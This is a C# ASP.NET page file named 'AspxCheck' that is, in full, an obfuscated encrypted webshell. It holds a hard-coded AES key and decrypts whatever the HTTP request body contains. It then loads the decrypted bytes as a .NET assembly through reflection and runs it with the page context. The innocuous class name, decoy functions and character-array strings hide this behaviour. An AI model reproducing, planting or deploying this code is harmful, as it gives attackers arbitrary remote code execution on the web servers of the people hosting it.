using System; using System.Text; using System.Reflection; using System.Web; using System.Web.SessionState; using System.Security.Cryptography;
public class AspxCheck : System.Web.UI.Page {
private string o8x2v35(int xr9os0qha){int ttb9bjl=11;return "cQRwAYw45mb3HhMEMD0WhOtmoTSKNvGiIdWV5ZBE1H5HwExJQxgJfozfx0kaim".Substring(ttb9bjl % 62,1);}private string u9gyd(int i5thictm){int ac54c7mnk=5;return "0c7nTgvDHVLRtPTrde7UwATi0".Substring(ac54c7mnk % 25,1);}
    protected void Body() {

Session.Add("k",new string(new char[]{'e','4','5','e','3','2','9','f','e','b','5','d','9','2','5','b'}));
byte[] huusfayqi=Encoding.Default.GetBytes(Session[0] + ""),v8mxj0=Request.BinaryRead(Request.ContentLength);
System.Security.Cryptography.RijndaelManaged opo7m3=new System.Security.Cryptography.RijndaelManaged();
byte[] cl5ostt=opo7m3.CreateDecryptor(huusfayqi,huusfayqi).TransformFinalBlock(v8mxj0,0,v8mxj0.Length);
object i2js4pl=typeof(Assembly).GetMethod(new string(new char[]{'L','o','a','d'}),new Type[]{typeof(byte[])}).Invoke(null,new object[]{cl5ostt});
object q764ub=((Assembly)i2js4pl).CreateInstance(new string(new char[]{'U'}));
q764ub.Equals(this);

    }
}
